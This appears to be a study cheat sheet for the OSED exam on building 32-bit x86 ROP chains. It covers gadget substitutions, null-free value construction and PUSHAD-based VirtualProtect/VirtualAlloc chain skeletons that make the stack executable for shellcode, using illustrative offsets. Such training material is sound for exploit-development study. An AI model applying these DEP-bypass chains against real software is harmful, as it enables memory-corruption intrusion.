# 🧩 OSED x86 ROP — Gadget Alternatives Cheat Sheet
 
> **Goal:** when the gadget you *want* doesn't exist, build it from the gadgets you *have*.
> All examples are **32-bit x86, Intel syntax** (`instr dest, src`).
> Gadget offsets in the Python snippets are **illustrative only**. Replace them with your own `rp++` output.
 
---
 
## 📑 Table of Contents
 
1. [Quick Equivalence Table](#-quick-equivalence-table)
2. [Arithmetic Alternatives (add / sub / adc / sbb)](#-arithmetic-alternatives)
3. [Increment / Decrement](#-increment--decrement)
4. [Negate Without NEG](#-negate-without-neg)
5. [Zeroing a Register](#-zeroing-a-register)
6. [Setting a Register to -1](#-setting-a-register-to--1-0xffffffff)
7. [Building Values Without Bad Chars](#-building-values-without-bad-chars--null-bytes)
8. [Byte-Level Value Building](#-byte-level-value-building)
9. [MOV reg, reg Alternatives](#-mov-reg-reg-alternatives)
10. [Multiply / Double](#️-multiply--double)
11. [Conditional Logic Without Jumps](#-conditional-logic-without-jumps)
12. [Getting ESP Into a Register](#-getting-esp-into-a-register)
13. [Dereferencing (Reading Memory)](#-dereferencing-reading-memory)
14. [Writing to Memory](#️-writing-to-memory)
15. [Moving to the Next Placeholder](#️-moving-to-the-next-placeholder-4)
16. [Stack Control & Padding](#-stack-control--padding)
17. [Gadgets Ending in CALL / JMP](#-gadgets-ending-in-call--jmp)
18. [Transferring Execution to the API](#-transferring-execution-to-the-api)
19. [The PUSHAD Technique](#-the-pushad-technique)
20. [Finding More Gadgets](#-finding-more-gadgets)
 
---
 
## 📋 Quick Equivalence Table
 
| Wanted gadget        | Alternatives                                                                 |
|----------------------|-------------------------------------------------------------------------------|
| `mov eax, ebx`       | `push ebx ; pop eax` · `xchg eax, ebx` · `xor eax,eax` + `add eax, ebx` · `lea eax,[ebx]` |
| `xor eax, eax`       | `sub eax, eax` · `and eax, 0` · `pop eax (0xFFFFFFFF)` + `inc eax` · `clc` + `sbb eax, eax` |
| `neg eax`            | `not eax` + `inc eax` · `xor eax, 0xFFFFFFFF` + `inc eax`                    |
| `inc eax`            | `add eax, 1` · `lea eax, [eax+1]` · `sub eax, 0xFFFFFFFF`                    |
| `dec eax`            | `add eax, 0xFFFFFFFF` · `lea eax, [eax-1]` · `sub eax, 1`                    |
| `sub eax, ecx`       | `neg ecx` + `add eax, ecx` · `not ecx` + `add eax, ecx` + `inc eax`           |
| `add eax, ecx`       | `adc eax, ecx` (after `clc`) · `or eax, ecx` (no overlapping bits) · `lea eax,[eax+ecx]` |
| `mov eax, [ecx]`     | `xor eax,eax` + `add eax,[ecx]` · `push [ecx] ; pop eax` · `lodsd` (esi=ecx)  |
| `mov [eax], ecx`     | `xchg [eax], ecx` · `add/or/xor [eax], ecx` (if [eax]=0) · `stosd` (edi=eax, eax=ecx) |
| `xor edx, edx`       | `cdq` (if EAX < 0x80000000) · `mul ecx` (if EAX = 0)                          |
| `mov esp, eax`       | `xchg eax, esp` · `push eax ; pop esp` · `mov ebp, eax` + `leave`            |
 
---
 
## ➕ Arithmetic Alternatives
 
| Instruction     | Result                   |
|-----------------|--------------------------|
| `add ecx, ebp`  | `ECX = ECX + EBP`        |
| `adc ecx, ebp`  | `ECX = ECX + EBP + CF`   |
| `sub ecx, ebp`  | `ECX = ECX - EBP`        |
| `sbb ecx, ebp`  | `ECX = ECX - EBP - CF`   |
 
**Controlling CF**
 
```nasm
clc ; ret     ; CF = 0
stc ; ret     ; CF = 1
```
 
> 💡 Place `clc` / `stc` **right before** the `adc` / `sbb` gadget, because earlier `add`, `sub` or `neg` gadgets change CF.
 
**OR instead of ADD** (when the bits being added are 0 in the register)
 
```nasm
or al, 0x02 ; ret     ; EAX = 0x40 -> 0x42
```
 
### 🆕 Example: `add eax, ecx` when you only have `adc`
 
```python
rop += [
    0x1a2b3 + base,   # clc ; ret            -> CF = 0
    0x4c5d6 + base,   # adc eax, ecx ; ret   -> EAX = EAX + ECX + 0
]
```
 
### 🆕 Example: `add eax, 1` for free with `stc` + `adc`
 
```python
rop += [
    0x0f00d + base,   # xor ecx, ecx ; ret   -> ECX = 0
    0x0beef + base,   # stc ; ret            -> CF = 1
    0x4c5d6 + base,   # adc eax, ecx ; ret   -> EAX = EAX + 0 + 1
]
```
 
---
 
## 🔼 Increment / Decrement
 
### Increment without `inc`
 
```nasm
lea ecx, [ecx+1] ; ret
add ecx, 1       ; ret
sub ecx, 0xFFFFFFFF ; ret        ; ECX - (-1) = ECX + 1
```
 
> 💡 `lea` doesn't change flags, so CF stays intact for a later `adc` / `sbb`.
 
### Decrement without `dec`
 
```nasm
pop ecx ; ret
0xFFFFFFFF
add eax, ecx ; ret               ; EAX + (-1)
```
```nasm
lea eax, [eax-1] ; ret
```
 
### Repeating small gadgets
 
When you only have `inc ecx` or `add eax, 8`, **repeat them**. Python keeps this short:
 
```python
# ECX += 17
rop += [0x0582b + base] * 17     # inc ecx ; ret
 
# EAX += 0x50  (10 x add eax, 8)
rop += [0x76096 + base] * 10     # add eax, 8 ; ret
```
 
> 💡 Mind your **buffer size**. Every repetition is 4 bytes. If the chain gets too long, build the value with a `pop` + `neg` instead.
 
---
 
## ➖ Negate Without NEG
 
Two's complement: `-x = ~x + 1`
 
```nasm
not ecx ; ret
inc ecx ; ret
```
```nasm
xor ecx, 0xFFFFFFFF ; ret
inc ecx ; ret
```
 
### 🆕 Example: negate via subtraction from zero
 
```nasm
xor eax, eax ; ret
sub eax, ecx ; ret               ; EAX = 0 - ECX = -ECX
```
 
---
 
## 🧹 Zeroing a Register
 
| Gadget(s)                                 | Notes                               |
|-------------------------------------------|-------------------------------------|
| `xor ecx, ecx`                            | The classic                         |
| `sub ecx, ecx`                            | Same result                         |
| `and ecx, 0`                              |                                     |
| `and ecx, eax`                            | If EAX = 0                          |
| `imul ecx, ecx, 0`                        | Rare but exists                     |
| `xchg ecx, eax`                           | If EAX is already 0                 |
| `pop ecx` (0xFFFFFFFF) → `not ecx`        | No null byte in the chain           |
| `pop ecx` (0xFFFFFFFF) → `inc ecx`        | Overflows to 0                      |
| `clc` → `sbb ecx, ecx`                    | `ECX - ECX - 0 = 0`                 |
| `shr ecx, 16` × 2                         | Shifts all 32 bits out              |
| `cdq`                                     | **EDX = 0** if EAX < 0x80000000      |
| `mul ecx`                                 | **EAX = EDX = 0** if EAX = 0         |
 
### 🆕 Example: zero **EDX** for free with `cdq`
 
```python
rop += [
    0x1111a + base,   # pop eax ; ret
    0x41414141,       #   any positive value (< 0x80000000)
    0x2222b + base,   # cdq ; ret           -> EDX = 0x00000000
]
```
 
### 🆕 Example: zero two registers in one gadget with `mul`
 
```python
rop += [
    0x0f00d + base,   # xor eax, eax ; ret
    0x3333c + base,   # mul ecx ; ret       -> EDX:EAX = 0 * ECX = 0
]
```
 
---
 
## 🔁 Setting a Register to -1 (0xFFFFFFFF)
 
```nasm
or eax, 0xFFFFFFFF ; ret
```
```nasm
xor eax, eax ; ret
dec eax ; ret
```
```nasm
stc ; ret
sbb eax, eax ; ret               ; 0 - 0 - 1 = -1
```
 
---
 
## 🚫 Building Values Without Bad Chars / Null Bytes
 
You usually need these values for `VirtualProtect` / `VirtualAlloc`:
 
| Value        | Meaning                          |
|--------------|----------------------------------|
| `0x00000040` | `PAGE_EXECUTE_READWRITE`         |
| `0x00001000` | `MEM_COMMIT`                     |
| `0x00000201` / `0x00000300` | `dwSize`          |
 
### Method overview for `0x00000040`
 
| Method  | Values to pop                         | Gadget             |
|---------|----------------------------------------|--------------------|
| **NEG** | `0xFFFFFFC0`                           | `neg eax`          |
| **NOT** | `0xFFFFFFBF`                           | `not eax`          |
| **ADD** | `0x11111151` + `0xEEEEEEEF`            | `add eax, ecx`     |
| **SUB** | `0x01010141` − `0x01010101`            | `sub eax, ecx`     |
| **XOR** | `0x41414101` ^ `0x41414141`            | `xor eax, ecx`     |
 
### NEG method (the most common)
 
```python
rop += [
    0x1111a + base,   # pop eax ; ret
    0xFFFFFFC0,       #   -0x40
    0x4444d + base,   # neg eax ; ret       -> EAX = 0x00000040
]
```
 
### 🆕 Example: `dwSize = 0x300` via NEG
 
```python
rop += [
    0x1111a + base,   # pop eax ; ret
    0xFFFFFD00,       #   -0x300
    0x4444d + base,   # neg eax ; ret       -> EAX = 0x00000300
]
```
 
### 🆕 Example: `MEM_COMMIT = 0x1000` via ADD overflow
 
```python
rop += [
    0x1111a + base,   # pop eax ; ret
    0x11112111,
    0x5555e + base,   # pop ecx ; ret
    0xEEEEEEEF,
    0x6666f + base,   # add eax, ecx ; ret  -> 0x1_00001000 -> EAX = 0x00001000
]
```
 
### 🆕 Example: `0x1000` via XOR with a key
 
```python
rop += [
    0x1111a + base,   # pop eax ; ret
    0x41415141,       #   0x1000 ^ 0x41414141
    0x5555e + base,   # pop ecx ; ret
    0x41414141,       #   key
    0x77770 + base,   # xor eax, ecx ; ret  -> EAX = 0x00001000
]
```
 
### 🆕 Example: `0x1000` via NOT
 
```python
rop += [
    0x1111a + base,   # pop eax ; ret
    0xFFFFEFFF,       #   ~0x1000
    0x88881 + base,   # not eax ; ret       -> EAX = 0x00001000
]
```
 
> 🐍 **Helper:** compute the values you need in Python:
> ```python
> neg  = lambda v: (-v) & 0xFFFFFFFF
> nott = lambda v: (~v) & 0xFFFFFFFF
> add_pair = lambda v, k=0x11111111: (k, (v - k) & 0xFFFFFFFF)
> xor_pair = lambda v, k=0x41414141: (v ^ k, k)
>
> hex(neg(0x40))          # '0xffffffc0'
> [hex(x) for x in add_pair(0x1000)]   # ['0x11111111', '0xeeeeffef']
> ```
> Always check that the generated values contain **no bad chars**. If they do, change the key.
 
---
 
## 🔢 Byte-Level Value Building
 
Use this when only 8-bit register gadgets (`al`, `ah`, ...) exist.
 
| Gadget          | Effect                              |
|-----------------|--------------------------------------|
| `inc ah`        | `EAX += 0x100`                       |
| `add ah, 0x10`  | `EAX += 0x1000`                      |
| `mov al, 0x40`  | Sets only the low byte               |
| `xchg al, ah`   | Moves a byte up or down by 8 bits    |
| `shl eax, 8`    | Shifts everything up a byte          |
| `rol eax, 8`    | Rotates bytes (nothing lost)         |
 
### 🆕 Example: `0x300` with byte gadgets
 
```python
rop += [
    0x0f00d + base,   # xor eax, eax ; ret  -> 0x00000000
    0x9999a + base,   # add ah, 3 ; ret     -> 0x00000300
]
```
 
### 🆕 Example: `0x40` with `inc al` only
 
```python
rop += [0x0f00d + base]          # xor eax, eax ; ret
rop += [0xaaaab + base] * 0x40   # inc al ; ret  (64x, long: prefer NEG if possible)
```
 
---
 
## 🔀 MOV reg, reg Alternatives
 
Target: **`mov eax, ebx`** (EAX ← EBX)
 
| Option | Gadget(s)                                         | Side effects                  |
|--------|---------------------------------------------------|-------------------------------|
| 1      | `push ebx ; pop eax`                              | None                          |
| 2      | `xchg eax, ebx`                                   | EBX gets the old EAX          |
| 3      | `xor eax, eax` → `add eax, ebx`                   | Flags                         |
| 4      | `xor eax, eax` → `or eax, ebx`                    | Flags                         |
| 5      | `lea eax, [ebx]`                                  | None                          |
| 6      | `imul eax, ebx, 1`                                | Flags                         |
| 7      | `mov [esi], ebx` → `mov eax, [esi]`               | Needs writable ESI            |
| 8      | `mov eax, ebx ; call [edx]`                       | `[edx]` = POP ; RET gadget    |
 
> 💡 `xchg eax, r32` is a **1-byte opcode** (`0x91`–`0x97`), so it appears very often.
 
### 🆕 Example: chained `xchg` to route a value
 
You need EBX → ECX but only have `xchg eax, ebx` and `xchg eax, ecx`:
 
```python
rop += [
    0xbbbbc + base,   # xchg eax, ebx ; ret   -> EAX = old EBX
    0xccccd + base,   # xchg eax, ecx ; ret   -> ECX = old EBX  ✅
]
```
 
### 🆕 Example: XOR swap (no `xchg` at all)
 
```nasm
xor eax, ebx ; ret
xor ebx, eax ; ret
xor eax, ebx ; ret               ; EAX <-> EBX swapped
```
 
---
 
## ✖️ Multiply / Double
 
| Gadget                     | Result   |
|----------------------------|----------|
| `add eax, eax`             | `x2`     |
| `shl eax, 1`               | `x2`     |
| `lea eax, [eax+eax*2]`     | `x3`     |
| `lea eax, [eax*4]`         | `x4`     |
| `shl eax, 4`               | `x16`    |
 
### 🆕 Example: `0x40` from `0x1` (no null-free pop needed)
 
```python
rop += [
    0x0f00d + base,   # xor eax, eax ; ret
    0xddddd + base,   # inc eax ; ret       -> 1
    0xeeeef + base,   # shl eax, 6 ; ret    -> 0x40   (or add eax, eax x6)
]
```
 
---
 
## 🧠 Conditional Logic Without Jumps
 
```nasm
neg eax ; ret          ; CF = 1 if EAX != 0
sbb eax, eax ; ret     ; EAX = 0 if it was 0, else 0xFFFFFFFF
and eax, ecx ; ret     ; EAX = ECX if original != 0, else 0
```
 
Use it as a **mask** to select between values when the chain must handle different runtime states.
 
---
 
## 📍 Getting ESP Into a Register
 
This is needed to **patch placeholders** in your skeleton (`VirtualProtect` args stored on the stack).
 
| Gadget(s)                          | Notes                          |
|------------------------------------|--------------------------------|
| `push esp ; pop eax`               | Most common                    |
| `mov eax, esp`                     |                                |
| `lea eax, [esp+0x10]`              | Track the offset               |
| `xor eax, eax` → `add eax, esp`    |                                |
| `push esp ; pop esi ; ret`         | Any register works             |
 
### 🆕 Example: point EAX at a placeholder 0x1C bytes back
 
```python
rop += [
    0x12340 + base,   # push esp ; pop esi ; ret    -> ESI = current ESP
    0x12350 + base,   # mov eax, esi ; ret
    0x5555e + base,   # pop ecx ; ret
    0xFFFFFFE4,       #   -0x1C  (no null bytes!)
    0x6666f + base,   # add eax, ecx ; ret          -> EAX = placeholder address
]
```
 
> 💡 Remember that the ESP value you capture is the ESP **at that moment**. Count the dwords between that gadget and the placeholder carefully in WinDbg (`dd esp L20`).
 
---
 
## 📖 Dereferencing (Reading Memory)
 
You often need this to read a function address from the **IAT**.
 
| Gadget(s)                               | Notes                                    |
|-----------------------------------------|------------------------------------------|
| `mov eax, [eax]`                        | The classic                              |
| `mov eax, [eax+0x0C]`                   | Subtract `0x0C` from EAX first           |
| `lodsd`                                 | `EAX = [ESI]`, `ESI += 4`                |
| `xor eax,eax` → `add eax, [ecx]`        | Also `or`/`xor eax, [ecx]`               |
| `push [eax] ; pop ebx`                  |                                          |
| `xchg eax, [ecx]`                       | ⚠️ Also **writes** EAX into `[ecx]`      |
 
### 🆕 Example: IAT read with a displacement gadget
 
Only `mov eax, [eax+0x10] ; ret` exists:
 
```python
rop += [
    0x1111a + base,   # pop eax ; ret
    IAT_VirtualProtect - 0x10,   # pre-subtract the displacement
    0xf0f0f + base,   # mov eax, [eax+0x10] ; ret  -> EAX = &VirtualProtect
]
```
 
> ⚠️ If `IAT - 0x10` contains a bad char, use the ADD/NEG tricks to build it.
 
---
 
## ✍️ Writing to Memory
 
| Gadget(s)                         | When to use                              |
|-----------------------------------|------------------------------------------|
| `mov [eax], ecx`                  | The classic                              |
| `mov [eax+0x8], ecx`              | Subtract 8 from EAX first                |
| `xchg [eax], ecx`                 | ECX gets clobbered                       |
| `stosd`                           | `[EDI] = EAX`, `EDI += 4`                |
| `add/or/xor [eax], ecx`           | Target dword is **0**                    |
| `xor [eax], ecx`                  | Target = known X → ECX = `X ^ wanted`    |
| `sub [eax], ecx`                  | Target = known X → ECX = `X - wanted`    |
| `mov [eax], ecx` → `add [eax], edx` | Write a **sum** (ECX + EDX)            |
 
### 🆕 Example: patch a `0x41414141` placeholder with `0x40` using XOR
 
```python
rop += [
    # EAX already points to the placeholder (holding 0x41414141)
    0x5555e + base,   # pop ecx ; ret
    0x41414101,       #   0x41414141 ^ 0x40
    0x13131 + base,   # xor [eax], ecx ; ret   -> [EAX] = 0x00000040 ✅
]
```
 
### 🆕 Example: `stosd` writes and moves forward
 
```python
# EDI -> first placeholder
rop += [
    0x1111a + base,   # pop eax ; ret
    0xdeadbeef,       #   value 1
    0x14141 + base,   # stosd ; ret        -> [EDI] = value1, EDI += 4
    0x1111a + base,   # pop eax ; ret
    0xcafebabe,       #   value 2
    0x14141 + base,   # stosd ; ret        -> next placeholder filled
]
```
 
---
 
## ➡️ Moving to the Next Placeholder (+4)
 
| Option                    | Notes                         |
|---------------------------|-------------------------------|
| `inc eax` × 4             | Easy to find                  |
| `add eax, 4`              |                               |
| `lea eax, [eax+4]`        | Keeps flags                   |
| `stosd` / `lodsd`         | Moves EDI / ESI automatically |
| `sub eax, 0xFFFFFFFC`     | `-(-4) = +4`                  |
 
```python
rop += [0x0582b + base] * 4     # inc eax ; ret  -> next dword
```
 
---
 
## 🧱 Stack Control & Padding
 
### Skipping data
 
```nasm
add esp, 0x10 ; ret              ; skip 16 bytes
pop r32 ; pop r32 ; ret          ; skip 8 bytes
```
 
### `retn N` gadgets: padding goes **after the next gadget**
 
```python
rop += [
    gadget_A,         # ... ; retn 0x8
    gadget_B,         # executed next
    0x41414141,       # junk eaten by retn 0x8
    0x41414141,
    gadget_C,
]
```
 
### Gadgets with extra pops
 
```python
rop += [
    0x15151 + base,   # mov eax, ecx ; pop esi ; ret
    0x41414141,       # junk for pop esi
]
```
 
### Stack pivots
 
| Gadget                 | Effect                           |
|------------------------|----------------------------------|
| `xchg eax, esp`        | ESP = EAX                        |
| `mov esp, eax`         |                                  |
| `pop esp`              | ESP = next dword on stack        |
| `leave`                | `mov esp, ebp ; pop ebp`         |
| `add esp, eax`         | Relative pivot                   |
 
---
 
## 📞 Gadgets Ending in CALL / JMP
 
Gadgets like `mov eax, ebx ; jmp edx` or `... ; call [edx]` are usable **if you prepare the target first**.
 
| Ending          | Put this in the target          |
|-----------------|----------------------------------|
| `jmp reg`       | Address of a `ret` (ROPNOP)      |
| `jmp [reg]`     | Pointer to a `ret`               |
| `call reg`      | Address of a `pop r32 ; ret`     |
| `call [reg]`    | Pointer to a `pop r32 ; ret`     |
 
### 🆕 Example: using `mov eax, ebx ; call edx`
 
```python
rop += [
    0x16161 + base,   # pop edx ; ret
    0x17171 + base,   #   pop esi ; ret  (eats the CALL's return address)
    0x18181 + base,   # mov eax, ebx ; call edx
    # -> call pushes ret addr -> pop esi removes it -> ret continues here ✅
    0x19191 + base,   # next gadget
]
```
 
> ⚠️ Use a "pop" register you don't care about (ESI/EDI/EBP usually).
 
---
 
## 🚀 Transferring Execution to the API
 
| Gadget             | Notes                                     |
|--------------------|-------------------------------------------|
| `jmp eax`          | EAX = function address                    |
| `call eax`         | Pushes return addr (plan for it)          |
| `jmp [eax]`        | EAX = **IAT entry**, no dereference needed |
| `push eax ; ret`   | Same as `jmp eax`                         |
| `xchg eax, esp ; ret` | Pivot to a prepared call frame         |
 
---
 
## 🧨 The PUSHAD Technique
 
`pushad` pushes **EAX, ECX, EDX, EBX, ESP (original), EBP, ESI, EDI**, in that order.
After `ret`, execution goes to EDI (ROPNOP) and then to ESI (the API). The API sees EBP as its return address and the next four dwords as its arguments.
 
### VirtualProtect vs VirtualAlloc at a glance
 
| Register | `VirtualProtect`                     | `VirtualAlloc`                       |
|----------|---------------------------------------|---------------------------------------|
| **EDI**  | ROPNOP                                | ROPNOP                                |
| **ESI**  | `&VirtualProtect`                     | `&VirtualAlloc`                       |
| **EBP**  | `jmp esp` (return address)            | `jmp esp` (return address)            |
| **ESP**  | `lpAddress` (auto)                    | `lpAddress` (auto)                    |
| **EBX**  | `dwSize` (`0x201`)                    | `dwSize` (`0x1`)                      |
| **EDX**  | `flNewProtect` (`0x40`)               | `flAllocationType` (`0x1000`)         |
| **ECX**  | `lpflOldProtect` (writable address)   | `flProtect` (`0x40`)                  |
| **EAX**  | NOPs                                  | NOPs                                  |
 
> 💡 For `VirtualAlloc` you **don't need a writable address**. ECX holds `0x40` instead, which often makes the chain easier.
 
### PUSHAD + VirtualProtect
 
`VirtualProtect(lpAddress, dwSize, flNewProtect, lpflOldProtect)`
 
After `pushad`, the stack (top → down) looks like this:
 
| Stack position | Register | `VirtualProtect` setup                     |
|----------------|----------|---------------------------------------------|
| `[esp+0x00]`   | **EDI**  | ROPNOP (`ret`)                              |
| `[esp+0x04]`   | **ESI**  | `VirtualProtect` address (dereferenced IAT) |
| `[esp+0x08]`   | **EBP**  | Return address → `jmp esp` / `push esp ; ret` |
| `[esp+0x0C]`   | **ESP**  | `lpAddress` (automatic → shellcode area)    |
| `[esp+0x10]`   | **EBX**  | `dwSize` (e.g. `0x201`)                     |
| `[esp+0x14]`   | **EDX**  | `flNewProtect` (`0x40`)                     |
| `[esp+0x18]`   | **ECX**  | `lpflOldProtect` (writable address)         |
| `[esp+0x1C]`   | **EAX**  | NOPs (`0x90909090`)                         |
 
### Flow
 
```
pushad ; ret
  └─ ret  -> EDI (ROPNOP) -> ret
              └─ ESI = VirtualProtect(lpAddress, dwSize, 0x40, lpflOldProtect)
                    └─ returns to EBP (jmp esp) -> NOPs -> shellcode 🎯
```
 
### 🆕 Example chain (structure)
 
```python
rop  = b""
# 1) EDX = 0x40       (set up the hardest registers FIRST)
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(0xFFFFFFC0)
rop += p32(0x4444d + base)   # neg eax ; ret
rop += p32(0x20202 + base)   # xchg eax, edx ; ret
 
# 2) EBX = 0x201
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(0xFFFFFDFF)
rop += p32(0x4444d + base)   # neg eax ; ret
rop += p32(0xbbbbc + base)   # xchg eax, ebx ; ret
 
# 3) ECX = writable address (.data)
rop += p32(0x5555e + base)   # pop ecx ; ret
rop += p32(writable_addr)
 
# 4) ESI = VirtualProtect (deref IAT)
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(IAT_VirtualProtect)
rop += p32(0x21212 + base)   # mov eax, [eax] ; ret
rop += p32(0x22222 + base)   # xchg eax, esi ; ret
 
# 5) EBP = jmp esp
rop += p32(0x23232 + base)   # pop ebp ; ret
rop += p32(jmp_esp)
 
# 6) EDI = ROPNOP
rop += p32(0x24242 + base)   # pop edi ; ret
rop += p32(0x25252 + base)   #   ret
 
# 7) EAX = NOPs
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(0x90909090)
 
# 8) Fire
rop += p32(0x26262 + base)   # pushad ; ret
```
 
> 💡 **Order matters.** Gadgets for later registers often clobber earlier ones. Set the registers that are **hardest to control** first and the easy `pop` ones last.
 
### PUSHAD + VirtualAlloc
 
`VirtualAlloc(lpAddress, dwSize, flAllocationType, flProtect)`
 
Calling `VirtualAlloc` with `MEM_COMMIT` on memory that is **already committed** (your stack) just changes its protection. So it works like `VirtualProtect` on the stack pages.
 
After `pushad`, the stack (top → down) looks like this:
 
| Stack position | Register | `VirtualAlloc` setup                         |
|----------------|----------|-----------------------------------------------|
| `[esp+0x00]`   | **EDI**  | ROPNOP (`ret`)                                |
| `[esp+0x04]`   | **ESI**  | `VirtualAlloc` address (dereferenced IAT)     |
| `[esp+0x08]`   | **EBP**  | Return address → `jmp esp` / `push esp ; ret` |
| `[esp+0x0C]`   | **ESP**  | `lpAddress` (automatic → shellcode area)      |
| `[esp+0x10]`   | **EBX**  | `dwSize` (`0x1`, rounded up to a full page)   |
| `[esp+0x14]`   | **EDX**  | `flAllocationType` (`0x1000` = `MEM_COMMIT`)  |
| `[esp+0x18]`   | **ECX**  | `flProtect` (`0x40` = `PAGE_EXECUTE_READWRITE`) |
| `[esp+0x1C]`   | **EAX**  | NOPs (`0x90909090`)                           |
 
> ⚠️ `dwSize = 0x1` covers one page (0x1000 bytes) from `lpAddress`. If your shellcode crosses a page boundary, use a bigger size such as `0x201` or `0x1000`.
 
### Flow
 
```
pushad ; ret
  └─ ret  -> EDI (ROPNOP) -> ret
              └─ ESI = VirtualAlloc(lpAddress, 0x1, 0x1000, 0x40)
                    └─ returns to EBP (jmp esp) -> NOPs -> shellcode 🎯
```
 
### 🆕 Example chain (structure)
 
```python
rop  = b""
# 1) EDX = 0x1000  (MEM_COMMIT)
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(0xFFFFF000)       #   -0x1000
rop += p32(0x4444d + base)   # neg eax ; ret       -> 0x00001000
rop += p32(0x20202 + base)   # xchg eax, edx ; ret
 
# 2) ECX = 0x40  (PAGE_EXECUTE_READWRITE)
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(0xFFFFFFC0)       #   -0x40
rop += p32(0x4444d + base)   # neg eax ; ret       -> 0x00000040
rop += p32(0xccccd + base)   # xchg eax, ecx ; ret
 
# 3) EBX = 0x1  (dwSize)
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(0xFFFFFFFF)       #   -1
rop += p32(0x4444d + base)   # neg eax ; ret       -> 0x00000001
rop += p32(0xbbbbc + base)   # xchg eax, ebx ; ret
 
# 4) ESI = VirtualAlloc (deref IAT)
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(IAT_VirtualAlloc)
rop += p32(0x21212 + base)   # mov eax, [eax] ; ret
rop += p32(0x22222 + base)   # xchg eax, esi ; ret
 
# 5) EBP = jmp esp
rop += p32(0x23232 + base)   # pop ebp ; ret
rop += p32(jmp_esp)
 
# 6) EDI = ROPNOP
rop += p32(0x24242 + base)   # pop edi ; ret
rop += p32(0x25252 + base)   #   ret
 
# 7) EAX = NOPs
rop += p32(0x1111a + base)   # pop eax ; ret
rop += p32(0x90909090)
 
# 8) Fire
rop += p32(0x26262 + base)   # pushad ; ret
```
 
### 🆕 Alternative values without NEG
 
| Register | Value    | ADD pair                       | XOR pair (key `0x41414141`)   | NOT          |
|----------|----------|--------------------------------|--------------------------------|--------------|
| EDX      | `0x1000` | `0x11112111` + `0xEEEEEEEF`    | `0x41415141` ^ `0x41414141`    | `0xFFFFEFFF` |
| ECX      | `0x40`   | `0x11111151` + `0xEEEEEEEF`    | `0x41414101` ^ `0x41414141`    | `0xFFFFFFBF` |
| EBX      | `0x1`    | `0x11111112` + `0xEEEEEEEF`    | `0x41414140` ^ `0x41414141`    | `0xFFFFFFFE` |
 
> 💡 If `VirtualAlloc` isn't in the IAT but another `kernel32` function is, read that IAT entry and **add the fixed offset** between the two functions (same `kernel32` build only).
 
---
 
## 🔍 Finding More Gadgets
 
- **Unaligned gadgets:** `rp-win.exe -f module.dll -r 5` finds instructions that start **in the middle** of other instructions. You often find `xchg` / `pop` / `ret` this way that don't exist "officially".
- **Don't skip `retn 0xN` gadgets.** They work fine with padding.
- **One-byte opcodes are everywhere:**
 
  | Opcode        | Instruction         |
  |---------------|---------------------|
  | `0x50`–`0x57` | `push r32`          |
  | `0x58`–`0x5F` | `pop r32`           |
  | `0x40`–`0x4F` | `inc` / `dec r32`   |
  | `0x91`–`0x97` | `xchg eax, r32`     |
  | `0x99`        | `cdq`               |
  | `0x60` / `0x61` | `pushad` / `popad` |
  | `0xF8` / `0xF9` | `clc` / `stc`      |
  | `0xC3`        | `ret`               |
 
- **Bad chars apply to gadget addresses too**, not only to your values. Filter them:
  ```bash
  rp-win.exe -f mod.dll -r 5 > gadgets.txt
  python3 filter.py gadgets.txt --bad "\x00\x0a\x0d"
  ```
- **Writable memory:** use the `.data` section of a **non-ASLR** module:
  ```
  !dh -s module          ; find the .data RVA
  !address <addr>        ; confirm PAGE_READWRITE
  dd <addr> L4           ; make sure it's unused (zeros)
  ```
- **Gadgets that end in `call [x]` / `jmp [x]`** are fine when you control the target and the call doesn't break your state.
 
---
 
> 🎯 **Mindset:** Every gadget is just a math operation on registers. If you can't find `X`, ask **"what combination of what I *do* have produces X?"**
 
